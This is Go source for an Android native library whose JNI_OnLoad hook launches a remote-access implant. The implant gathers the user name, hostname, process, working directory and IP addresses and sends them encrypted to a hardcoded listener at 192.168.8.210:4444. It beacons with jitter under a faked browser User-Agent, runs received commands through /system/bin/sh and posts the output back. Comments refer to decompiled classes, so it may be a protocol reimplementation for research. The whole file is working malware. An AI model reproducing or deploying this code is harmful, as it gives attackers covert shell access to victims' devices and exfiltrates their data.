package main

/*
typedef int jint;
typedef void JavaVM;
#define JNI_VERSION_1_6 0x00010006
*/
import "C"

import (
	"bytes"
	"crypto/aes"
	"crypto/cipher"
	"crypto/rand"
	"crypto/rsa"
	"crypto/x509"
	"encoding/base64"
	"encoding/binary"
	"fmt"
	"io"
	mathrand "math/rand"
	"net"
	"net/http"
	"os"
	"os/exec"
	"os/user"
	"strings"
	"time"
	"unsafe"
)

// RSA-2048 public key DER (294 bytes from metadata_key table)
// modulus: cc4afa298f473c...
var rsaPubKeyDER = []byte{
	0x30, 0x82, 0x01, 0x22, 0x30, 0x0d, 0x06, 0x09, 0x2a, 0x86, 0x48, 0x86, 0xf7, 0x0d, 0x01, 0x01,
	0x01, 0x05, 0x00, 0x03, 0x82, 0x01, 0x0f, 0x00, 0x30, 0x82, 0x01, 0x0a, 0x02, 0x82, 0x01, 0x01,
	0x00, 0xcc, 0x4a, 0xfa, 0x29, 0x8f, 0x47, 0x3c, 0x21, 0x1a, 0xad, 0x0f, 0x2a, 0x6f, 0xc8, 0x2b,
	0x08, 0xb2, 0x51, 0x57, 0x13, 0x10, 0xff, 0xb0, 0x4b, 0x5f, 0x98, 0x80, 0x95, 0xc3, 0x75, 0xde,
	0xa4, 0xf6, 0x9d, 0x56, 0xb3, 0xdc, 0xdd, 0x33, 0x13, 0x79, 0x58, 0x17, 0x2f, 0x40, 0xa2, 0x24,
	0x4e, 0x33, 0xfb, 0x77, 0x6c, 0x10, 0xfa, 0x56, 0xe3, 0x50, 0xb1, 0xd3, 0x96, 0x55, 0x9b, 0xb6,
	0x32, 0x3c, 0x00, 0x42, 0xd6, 0x4b, 0x0a, 0xe2, 0xf3, 0x23, 0xe1, 0x07, 0x2d, 0xee, 0xd9, 0x00,
	0xb9, 0x73, 0x0e, 0xb0, 0x03, 0xf9, 0x11, 0xa1, 0x3f, 0x31, 0xa7, 0x05, 0x6c, 0x84, 0xd3, 0x8e,
	0xde, 0x2a, 0x9e, 0xe0, 0xe1, 0x1a, 0x7a, 0xb8, 0xf3, 0x69, 0x62, 0x4e, 0x4e, 0xe2, 0xec, 0x48,
	0x9f, 0x6b, 0xf4, 0xa6, 0xec, 0x6b, 0xbd, 0xf9, 0x3f, 0x57, 0xb8, 0x07, 0x7a, 0x44, 0xc3, 0x01,
	0xa2, 0xe3, 0x82, 0x83, 0x2c, 0x06, 0xc3, 0xa8, 0x4e, 0x0e, 0x29, 0x4a, 0x87, 0x35, 0xf9, 0x37,
	0x45, 0x66, 0x10, 0x0b, 0x93, 0xd6, 0x54, 0x69, 0xde, 0xd3, 0x6b, 0x43, 0xff, 0xf9, 0x09, 0xff,
	0x39, 0x3b, 0x6a, 0x1c, 0xd5, 0x4a, 0x16, 0x73, 0xb9, 0x51, 0x11, 0x23, 0xb1, 0x3f, 0x6f, 0xc5,
	0x70, 0x30, 0xa3, 0xbe, 0x43, 0x82, 0x7a, 0xa5, 0x22, 0x7e, 0x26, 0xb4, 0xb1, 0x0a, 0xb6, 0x46,
	0x61, 0xa2, 0xcd, 0x3b, 0xb0, 0xfd, 0xd7, 0x02, 0x96, 0xed, 0x94, 0x8a, 0x90, 0x05, 0x84, 0x7a,
	0xa0, 0x53, 0x5a, 0x40, 0xeb, 0xbb, 0xa4, 0x4e, 0x63, 0xee, 0x3b, 0x34, 0x27, 0x98, 0x56, 0x15,
	0xe3, 0x36, 0x5e, 0x11, 0xec, 0xaa, 0x27, 0x97, 0x31, 0x58, 0x61, 0x6f, 0x02, 0x72, 0xad, 0x4b,
	0x54, 0x06, 0x53, 0xcb, 0xa7, 0x0f, 0x1b, 0x1f, 0x3c, 0xcd, 0x3d, 0x36, 0x14, 0xe8, 0xb0, 0x3c,
	0x75, 0x02, 0x03, 0x01, 0x00, 0x01,
}

const (
	serverURL   = "http://192.168.8.210:4444"
	metaPrefix  = "metaPrefix"
	metaSuffix  = "metaSuffix"
	sleepBase   = 5
	sleepJitter = 5
	maxChunk    = 245
	rsaBlock    = 256
)

// Wire byte constants (from f.class decompilation)
const (
	osLINUX       byte = 0x02
	archX64       byte = 0x01
	algoAES128CBC byte = 0x01
)

// TLV tag constants
const (
	tagAlgo   byte = 0x01
	tagIV     byte = 0x02
	tagRSA    byte = 0x10
	tagGUID   byte = 0x01
	tagUser   byte = 0x02
	tagProc   byte = 0x03
	tagPID    byte = 0x04
	tagWD     byte = 0x05
	tagOS     byte = 0x06
	tagOSMaj  byte = 0x07
	tagOSMin  byte = 0x08
	tagIPs    byte = 0x09
	tagHost   byte = 0x0a
	tagPArch  byte = 0x0b
	tagOArch  byte = 0x0c
	tagANSI   byte = 0x0d
	tagInteg  byte = 0x0e
	tagAESKey byte = 0x10
)

func tlv(tag byte, data []byte) []byte {
	buf := make([]byte, 5+len(data))
	buf[0] = tag
	binary.LittleEndian.PutUint32(buf[1:5], uint32(len(data)))
	copy(buf[5:], data)
	return buf
}

func container(innerTag byte, body []byte) []byte {
	return tlv(0x80|innerTag, body)
}

func rsaEncryptChunks(pub *rsa.PublicKey, data []byte) []byte {
	var out bytes.Buffer
	for i := 0; i < len(data); i += maxChunk {
		end := i + maxChunk
		if end > len(data) {
			end = len(data)
		}
		ct, err := rsa.EncryptPKCS1v15(rand.Reader, pub, data[i:end])
		if err != nil {
			panic(err)
		}
		out.Write(ct)
	}
	return out.Bytes()
}

func xorEncode(data []byte) []byte {
	keyByte := make([]byte, 1)
	rand.Read(keyByte)
	k := keyByte[0]
	out := make([]byte, 1+len(data))
	out[0] = k
	for i, b := range data {
		out[1+i] = b ^ k
	}
	return out
}

func pkcs7Pad(data []byte, bs int) []byte {
	pad := bs - len(data)%bs
	return append(data, bytes.Repeat([]byte{byte(pad)}, pad)...)
}

func pkcs7Unpad(data []byte) []byte {
	if len(data) == 0 {
		return data
	}
	pad := int(data[len(data)-1])
	if pad == 0 || pad > aes.BlockSize || pad > len(data) {
		return data
	}
	return data[:len(data)-pad]
}

func aesCBCEncrypt(key, iv, plain []byte) []byte {
	block, _ := aes.NewCipher(key)
	padded := pkcs7Pad(plain, block.BlockSize())
	ct := make([]byte, len(padded))
	cipher.NewCBCEncrypter(block, iv).CryptBlocks(ct, padded)
	return ct
}

func aesCBCDecrypt(key, iv, ciphertext []byte) []byte {
	if len(ciphertext) == 0 || len(ciphertext)%aes.BlockSize != 0 {
		return nil
	}
	block, _ := aes.NewCipher(key)
	pt := make([]byte, len(ciphertext))
	cipher.NewCBCDecrypter(block, iv).CryptBlocks(pt, ciphertext)
	return pkcs7Unpad(pt)
}

func getLocalIPs() string {
	var ips []string
	ifaces, _ := net.Interfaces()
	for _, iface := range ifaces {
		if iface.Flags&net.FlagLoopback != 0 {
			continue
		}
		addrs, _ := iface.Addrs()
		for _, addr := range addrs {
			var ip net.IP
			switch v := addr.(type) {
			case *net.IPNet:
				ip = v.IP
			case *net.IPAddr:
				ip = v.IP
			}
			if ip != nil && ip.To4() != nil {
				ips = append(ips, ip.String())
			}
		}
	}
	if len(ips) == 0 {
		return "127.0.0.1"
	}
	return strings.Join(ips, " ")
}

func buildRegistrationCookie(pub *rsa.PublicKey) ([]byte, []byte, []byte) {
	// Random agent GUID (16 bytes)
	guid := make([]byte, 16)
	rand.Read(guid)

	// AES session key: first 16 = cipher key, last 16 = IV for agent→server POSTs
	aesSessionKey := make([]byte, 32)
	rand.Read(aesSessionKey)

	// Command IV: used by server to encrypt commands sent to this agent
	commandIV := make([]byte, 16)
	rand.Read(commandIV)

	hostname, _ := os.Hostname()
	usr, _ := user.Current()
	username := usr.Username
	proc, _ := os.Executable()
	pid := uint32(os.Getpid())
	wd, _ := os.Getwd()
	ips := getLocalIPs()

	pidBuf := make([]byte, 4)
	binary.LittleEndian.PutUint32(pidBuf, pid)

	ansiPageBuf := make([]byte, 4) // all zeros

	// Build inner metadata TLV fields
	var innerBody bytes.Buffer
	innerBody.Write(tlv(tagGUID, guid))
	innerBody.Write(tlv(tagUser, []byte(username)))
	innerBody.Write(tlv(tagProc, []byte(proc)))
	innerBody.Write(tlv(tagPID, pidBuf))
	innerBody.Write(tlv(tagWD, []byte(wd)))
	innerBody.Write(tlv(tagOS, []byte{osLINUX}))
	innerBody.Write(tlv(tagOSMaj, []byte{12})) // Android 12
	innerBody.Write(tlv(tagOSMin, []byte{0}))
	innerBody.Write(tlv(tagIPs, []byte(ips)))
	innerBody.Write(tlv(tagHost, []byte(hostname)))
	innerBody.Write(tlv(tagPArch, []byte{archX64})) // X64 (closest for ARM64)
	innerBody.Write(tlv(tagOArch, []byte{archX64}))
	innerBody.Write(tlv(tagANSI, ansiPageBuf))
	innerBody.Write(tlv(tagInteg, []byte("Medium")))
	innerBody.Write(tlv(tagAESKey, aesSessionKey))

	// Wrap in container: inner tag = 0x01 → container tag = 0x81
	innerContainer := container(0x01, innerBody.Bytes())

	// RSA-encrypt in ≤245-byte chunks
	rsaData := rsaEncryptChunks(pub, innerContainer)

	// Build outer TLV container: inner tag = 0x12 → container tag = 0x92
	var outerBody bytes.Buffer
	outerBody.Write(tlv(tagAlgo, []byte{algoAES128CBC}))
	outerBody.Write(tlv(tagIV, commandIV))
	outerBody.Write(tlv(tagRSA, rsaData))
	outerContainer := container(0x12, outerBody.Bytes())

	// XOR encode
	encoded := xorEncode(outerContainer)

	// Base64
	cookieData := base64.StdEncoding.EncodeToString(encoded)
	cookieValue := []byte(metaPrefix + cookieData + metaSuffix)

	return cookieValue, aesSessionKey, commandIV
}

// parseTLV reads a single TLV and returns tag, value, remaining bytes
func parseTLV(data []byte) (byte, []byte, []byte) {
	if len(data) < 5 {
		return 0, nil, nil
	}
	tag := data[0]
	length := binary.LittleEndian.Uint32(data[1:5])
	end := 5 + int(length)
	if end > len(data) {
		return 0, nil, nil
	}
	return tag, data[5:end], data[end:]
}

// parseAllTLV reads all TLVs from buf, returning map tag→value
func parseAllTLV(buf []byte) map[byte][]byte {
	result := make(map[byte][]byte)
	for len(buf) >= 5 {
		tag, val, rest := parseTLV(buf)
		if val == nil {
			break
		}
		result[tag] = val
		buf = rest
	}
	return result
}

func execCommand(cmdStr string) string {
	out, err := exec.Command("/system/bin/sh", "-c", cmdStr).CombinedOutput()
	if err != nil {
		return string(out) + "\nError: " + err.Error()
	}
	return string(out)
}

func run() {
	// Parse RSA public key
	pub, err := x509.ParsePKIXPublicKey(rsaPubKeyDER)
	if err != nil {
		fmt.Fprintln(os.Stderr, "RSA key parse error:", err)
		return
	}
	rsaPub := pub.(*rsa.PublicKey)

	// Build registration cookie
	cookieValue, aesSessionKey, commandIV := buildRegistrationCookie(rsaPub)
	aesKey := aesSessionKey // 32 bytes → AES-256-CBC (server stores and uses full 32-byte key)

	client := &http.Client{
		Timeout: 30 * time.Second,
		Transport: &http.Transport{
			DisableKeepAlives: false,
		},
	}

	fmt.Fprintln(os.Stderr, "[*] Registering with listener at", serverURL)

	// Send registration GET
	req, _ := http.NewRequest("GET", serverURL+"/get", nil)
	req.Header.Set("Cookie", "JWT_SESSION="+string(cookieValue))
	req.Header.Set("User-Agent", "Mozilla/5.0 (Linux; Android 12; Pixel 9a) AppleWebKit/537.36")

	resp, err := client.Do(req)
	if err != nil {
		fmt.Fprintln(os.Stderr, "[!] Registration failed:", err)
		return
	}
	body, _ := io.ReadAll(resp.Body)
	resp.Body.Close()

	fmt.Fprintln(os.Stderr, "[+] Registered! Status:", resp.StatusCode, "Response:", len(body), "bytes")

	// Process initial response if any
	if len(body) > 0 {
		processResponse(body, aesKey, commandIV, cookieValue, client)
	}

	// Beacon loop
	for {
		sleep := time.Duration(sleepBase+mathrand.Intn(sleepJitter+1)) * time.Second
		time.Sleep(sleep)

		req, _ := http.NewRequest("GET", serverURL+"/get", nil)
		req.Header.Set("Cookie", "JWT_SESSION="+string(cookieValue))
		req.Header.Set("User-Agent", "Mozilla/5.0 (Linux; Android 12; Pixel 9a) AppleWebKit/537.36")

		resp, err := client.Do(req)
		if err != nil {
			fmt.Fprintln(os.Stderr, "[!] Beacon error:", err)
			continue
		}
		body, _ := io.ReadAll(resp.Body)
		resp.Body.Close()

		if len(body) > 0 {
			fmt.Fprintln(os.Stderr, "[*] Got response:", len(body), "bytes")
			processResponse(body, aesKey, commandIV, cookieValue, client)
		}
	}
}

// buildCryptoRecord serializes a CryptoDataRecord TLV (server wire format for encrypted data).
// Layout: container(0x13) { isEncrypted(0x01)=true, iv(0x04)=16B, data(0x10)=ciphertext }
func buildCryptoRecord(aesKey, plaintext []byte) []byte {
	iv := make([]byte, 16)
	rand.Read(iv)
	ct := aesCBCEncrypt(aesKey, iv, plaintext)

	var body bytes.Buffer
	body.Write(tlv(0x01, []byte{0x01})) // isEncrypted = true
	body.Write(tlv(0x04, iv))           // initializationVector
	body.Write(tlv(0x10, ct))           // encryptedData
	return container(0x13, body.Bytes())
}

// parseCryptoRecord deserializes a CryptoDataRecord TLV and returns decrypted plaintext.
func parseCryptoRecord(body, aesKey []byte) []byte {
	if len(body) < 5 {
		fmt.Fprintf(os.Stderr, "[!] CryptoRecord too short: %d bytes\n", len(body))
		return nil
	}

	outerTag, inner, _ := parseTLV(body)
	if outerTag != 0x93 {
		fmt.Fprintf(os.Stderr, "[!] Expected CryptoRecord container tag 0x93, got 0x%02x\n", outerTag)
		// Try treating the whole body as inner content (no container wrapper)
		inner = body
	}

	fields := parseAllTLV(inner)

	iv, hasIV := fields[0x04]
	ct, hasCT := fields[0x10]
	if !hasIV || !hasCT {
		fmt.Fprintf(os.Stderr, "[!] CryptoRecord missing IV(0x04=%v) or ciphertext(0x10=%v)\n", hasIV, hasCT)
		fmt.Fprintf(os.Stderr, "[!] Raw body hex: %x\n", body)
		return nil
	}

	pt := aesCBCDecrypt(aesKey, iv, ct)
	if pt == nil {
		fmt.Fprintf(os.Stderr, "[!] AES-CBC decrypt failed (len=%d, len%%16=%d)\n", len(ct), len(ct)%16)
		return nil
	}
	return pt
}

// executeShCommand parses "[SHELL] -c "cmd"" and runs it.
func executeShCommand(cmdStr string) string {
	const shPrefix = "[SHELL] -c "
	if strings.HasPrefix(cmdStr, shPrefix) {
		rest := cmdStr[len(shPrefix):]
		// Strip surrounding quotes and unescape \" and \\
		if len(rest) >= 2 && rest[0] == '"' && rest[len(rest)-1] == '"' {
			rest = rest[1 : len(rest)-1]
			rest = strings.ReplaceAll(rest, `\"`, `"`)
			rest = strings.ReplaceAll(rest, `\\`, `\`)
		}
		fmt.Fprintln(os.Stderr, "[*] sh:", rest)
		return execCommand(rest)
	}
	// stdin-only mode: treat cmdStr after [SHELL] as passthrough
	if strings.HasPrefix(cmdStr, "[SHELL]") {
		rest := strings.TrimPrefix(cmdStr, "[SHELL]")
		rest = strings.TrimSpace(rest)
		return execCommand(rest)
	}
	return "[agent] Unknown shell command format: " + cmdStr
}

func processResponse(body, aesKey, commandIV, cookieValue []byte, client *http.Client) {
	_ = commandIV

	pt := parseCryptoRecord(body, aesKey)
	if pt == nil {
		return
	}

	fmt.Fprintln(os.Stderr, "[*] Decrypted", len(pt), "bytes")
	fmt.Fprintf(os.Stderr, "[*] Decrypted hex: %x\n", pt)

	if len(pt) < 5 {
		fmt.Fprintln(os.Stderr, "[!] Payload too short")
		return
	}

	// Outer container (tag=0x83 = 0x80|0x03)
	outerTag, outerBody, _ := parseTLV(pt)
	fmt.Fprintf(os.Stderr, "[*] Cmd container: tag=0x%02x len=%d\n", outerTag, len(outerBody))
	if outerBody == nil {
		fmt.Fprintf(os.Stderr, "[!] Invalid TLV, raw: %x\n", pt)
		return
	}

	outerFields := parseAllTLV(outerBody)

	// tag=0x01: command ID (LE int32)
	// tag=0x02: command type (LE int32, 7=sh)
	// tag=0x83: nested container with command params
	var cmdID, cmdType uint32
	if cmdIDBytes, ok := outerFields[0x01]; ok && len(cmdIDBytes) >= 4 {
		cmdID = binary.LittleEndian.Uint32(cmdIDBytes)
	}
	if cmdTypeBytes, ok := outerFields[0x02]; ok && len(cmdTypeBytes) >= 4 {
		cmdType = binary.LittleEndian.Uint32(cmdTypeBytes)
	}
	innerData := outerFields[0x83]

	fmt.Fprintf(os.Stderr, "[*] cmdID=%d cmdType=%d innerLen=%d\n", cmdID, cmdType, len(innerData))

	innerFields := parseAllTLV(innerData)
	cmdStr := string(innerFields[0x01])
	fmt.Fprintln(os.Stderr, "[*] cmdStr:", cmdStr)

	var output string
	switch cmdType {
	case 7: // sh
		output = executeShCommand(cmdStr)
	default:
		output = fmt.Sprintf("[agent] Unhandled command type %d: %s", cmdType, cmdStr)
		fmt.Fprintln(os.Stderr, "[!]", output)
	}

	fmt.Fprintln(os.Stderr, "[*] Output:", len(output), "bytes")

	// POST: domain.e.d CommandResult TLV wrapped in CryptoDataRecord
	// domain.e.d: @b(iq=4)=container(0x84) { commandId(LE32), resultBuffer(bytes), status(byte=2=SUCCESS) }
	cmdIDBuf := make([]byte, 4)
	binary.LittleEndian.PutUint32(cmdIDBuf, cmdID)
	var resultBody bytes.Buffer
	resultBody.Write(tlv(0x01, cmdIDBuf))       // commandId
	resultBody.Write(tlv(0x02, []byte(output))) // resultBuffer (raw output bytes)
	resultBody.Write(tlv(0x03, []byte{0x02}))   // status = 2 (SUCCESS)
	resultRecord := container(0x04, resultBody.Bytes())

	postBody := buildCryptoRecord(aesKey, resultRecord)
	postReq, _ := http.NewRequest("POST", serverURL+"/post", bytes.NewReader(postBody))
	postReq.Header.Set("Cookie", "JWT_SESSION="+string(cookieValue))
	postReq.Header.Set("User-Agent", "Mozilla/5.0 (Linux; Android 12; Pixel 9a) AppleWebKit/537.36")
	postReq.Header.Set("Content-Type", "application/octet-stream")

	postResp, err := client.Do(postReq)
	if err != nil {
		fmt.Fprintln(os.Stderr, "[!] POST error:", err)
		return
	}
	postResp.Body.Close()
	fmt.Fprintln(os.Stderr, "[+] Result posted, status:", postResp.StatusCode)
}

//export JNI_OnLoad
func JNI_OnLoad(vm *C.JavaVM, reserved unsafe.Pointer) C.jint {
	go run()
	return C.JNI_VERSION_1_6
}

func main() {}
